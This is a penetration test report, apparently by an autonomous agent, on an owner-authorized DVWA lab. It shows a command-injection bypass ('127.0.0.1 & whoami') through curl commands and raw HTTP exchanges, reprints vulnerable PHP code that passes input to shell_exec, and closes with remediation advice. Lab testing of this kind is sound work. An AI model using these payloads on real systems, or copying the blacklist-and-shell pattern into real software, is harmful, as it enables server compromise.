# Penetration Test Report — DVWA Command Injection, Security: Medium

Date: 2026-08-18
Tester: ultron (autonomous offensive-security agent)
Engagement path: engagements/dvwa/command-injection/medium/

## 1. Target & scope

- Target: DVWA (Damn Vulnerable Web Application) on the owner's Windows host
  at http://[REDACTED_INTERNAL_IP]/dvwa/
- Module: Vulnerability: Command Injection — /dvwa/vulnerabilities/exec/
- Security level: medium
- Authorization: owner-authorized engagement against the owner's own lab.
- Constraints honored: all attack traffic executed from Kali through the Burp
  proxy at http://[REDACTED_INTERNAL_IP]:8080; screenshots captured under the approved
  browser-evidence exception.

## 2. Summary

At security level MEDIUM, the Command Injection module remains critically
vulnerable. The application attempts to block exploitation by removing only `&&`
and `;` from the `ip` input before executing a shell `ping` command. That defense
fails on Windows because the single `&` separator is still allowed.

The exact payload `127.0.0.1 & whoami` caused the server to return both normal
ping output and `[REDACTED_HOST\REDACTED_USER]`, proving operating-system command execution.

Plain-English takeaway:
- the developer tried to secure the feature
- but they blocked only some dangerous characters
- one allowed separator was enough to bypass the defense completely

Overall severity: CRITICAL

## 3. Step-by-step narrative

### Phase 0 — Pre-flight
- Kali MCP health check: healthy
- Burp MCP reachable
- Burp proxy path verified with a canary request recorded in proxy history
- Note: Kali health still reported dirb/gobuster/nikto/nmap unavailable, but
  curl-based web testing was sufficient for this engagement

### Phase 1 — Authentication and setup
The tester authenticated to DVWA as `admin/password` through the Burp proxy,
then set the DVWA security level to `medium`.

### Phase 2 — Baseline understanding
The medium page still exposes the same "ping a device" feature and still sends
user-controlled input to a shell command. The only visible defense in the source
code is a blacklist that strips:
- `&&`
- `;`

### Phase 3 — Negative control and bypass
First, the tester used a blocked payload:

`127.0.0.1 && whoami`

Result:
- the page returned `Bad parameter whoami.`
- this showed that the application did remove `&&`

Then the tester used the bypass payload:

`127.0.0.1 & whoami`

Result:
- the page returned normal ping output
- followed by `[REDACTED_HOST\REDACTED_USER]`
- this proved that the remaining `&` separator was enough to execute a second OS command

Representative requests:

Blocked control:

```bash
curl -sS -i -x http://[REDACTED_INTERNAL_IP]:8080 -b dvwa_cmdi_med.jar -X POST \
  http://[REDACTED_INTERNAL_IP]/dvwa/vulnerabilities/exec/ \
  --data-urlencode "ip=127.0.0.1 && whoami" \
  --data-urlencode "Submit=Submit"
```

Successful bypass:

```bash
curl -sS -i -x http://[REDACTED_INTERNAL_IP]:8080 -b dvwa_cmdi_med.jar -X POST \
  http://[REDACTED_INTERNAL_IP]/dvwa/vulnerabilities/exec/ \
  --data-urlencode "ip=127.0.0.1 & whoami" \
  --data-urlencode "Submit=Submit"
```

## 4. Exploitation evidence

Payload staged in the form:

![Medium command injection payload in the IP field](evidence/2026-08-18_F-002_payload_form.png)

Rendered result showing command execution:

![Medium command injection result showing whoami output](evidence/2026-08-18_F-002_result.png)

Verbatim proving exchanges:

Blocked control HTTP Request
```http
POST /dvwa/vulnerabilities/exec/ HTTP/1.1
Host: [REDACTED_INTERNAL_IP]
User-Agent: curl/8.20.0
Accept: */*
Content-Type: application/x-www-form-urlencoded
Cookie: PHPSESSID=[REDACTED]; security=medium
Content-Length: 39

ip=127.0.0.1+%26%26+whoami&Submit=Submit
```

Blocked control HTTP Response
```http
HTTP/1.1 200 OK
Date: Tue, 18 Aug 2026 08:07:47 GMT
Server: Apache/2.4.58 (Win64) OpenSSL/3.1.3 PHP/8.2.12
X-Powered-By: PHP/8.2.12
Content-Type: text/html;charset=utf-8

...
<pre>Bad parameter whoami.</pre>
```

Successful bypass HTTP Request
```http
POST /dvwa/vulnerabilities/exec/ HTTP/1.1
Host: [REDACTED_INTERNAL_IP]
User-Agent: curl/8.20.0
Accept: */*
Content-Type: application/x-www-form-urlencoded
Cookie: PHPSESSID=[REDACTED]; security=medium
Content-Length: 37

ip=127.0.0.1+%26+whoami&Submit=Submit
```

Successful bypass HTTP Response
```http
HTTP/1.1 200 OK
Date: Tue, 18 Aug 2026 08:07:47 GMT
Server: Apache/2.4.58 (Win64) OpenSSL/3.1.3 PHP/8.2.12
X-Powered-By: PHP/8.2.12
Content-Type: text/html;charset=utf-8

...
<pre>[REDACTED_HOST\REDACTED_USER]
</pre>
```

Why these exchanges prove the finding:
- the `&&` version shows the blacklist did remove one pattern
- the single `&` version still returns `[REDACTED_HOST\REDACTED_USER]`, proving the defense is incomplete and command execution remains possible

Additional evidence:
- Burp proxy history contains the full proxied requests/responses
- findings log: [findings.md](findings.md)

## 5. Vulnerabilities found

### F-002 — Blacklist bypass command injection in `ip` (CRITICAL)

Vulnerable code:

```php
if( isset( $_POST[ 'Submit' ]  ) ) {
    $target = $_REQUEST[ 'ip' ];
    $substitutions = array(
        '&&' => '',
        ';'  => '',
    );
    $target = str_replace( array_keys( $substitutions ), $substitutions, $target );
    if( stristr( php_uname( 's' ), 'Windows NT' ) ) {
        $cmd = shell_exec( 'ping  ' . $target );
    }
    else {
        $cmd = shell_exec( 'ping  -c 4 ' . $target );
    }
    $html .= "<pre>{$cmd}</pre>";
}
```

Why it is vulnerable:
The code still executes user input inside a shell command. The blacklist is too
narrow: removing `&&` and `;` does not make shell execution safe, because other
metacharacters remain available. On Windows, a single `&` is enough to chain a
second command.

File/path reference:
- `D:\xampp\htdocs\dvwa\vulnerabilities\exec\source\medium.php`

Impact:
- remote code execution in the web-server context
- host and account enumeration
- continued path toward file access or broader system compromise
- false confidence from an incomplete defense

## 6. Objective / outcome

Confirmed outcome:
- command injection achieved at security level medium
- blocked control: `127.0.0.1 && whoami`
- successful bypass: `127.0.0.1 & whoami`
- observed command output: `[REDACTED_HOST\REDACTED_USER]`

## 7. Remediation

1. Remove shell invocation for user-controlled input.
   - This is the real fix.
2. Do not rely on blacklists.
   - Blocking only a few metacharacters does not secure command execution.
3. Use strict allowlist validation.
   - If the field is meant to contain an IP address, validate only legal IP syntax.
4. Prefer safe libraries over command execution.
   - If reachability testing is needed, use a backend implementation that does not call the shell.
5. Run the web server with the least privileges possible.
   - This reduces harm if a defect survives.
6. Add logging and alerting for command-injection indicators.
   - examples: `&`, `|`, `&&`, `;`, backticks, command names, malformed network targets

## 8. Evidence index

- [findings.md](findings.md)
- [evidence/2026-08-18_F-002_payload_form.png](evidence/2026-08-18_F-002_payload_form.png)
- [evidence/2026-08-18_F-002_result.png](evidence/2026-08-18_F-002_result.png)

## 9. Conclusion

The medium-level DVWA command-injection lab is still fully exploitable. The
attempted defense is cosmetic rather than effective: it blocks some syntax but
leaves other dangerous shell separators untouched. This is a useful example of
why blacklist filtering is not a reliable security control for command execution.
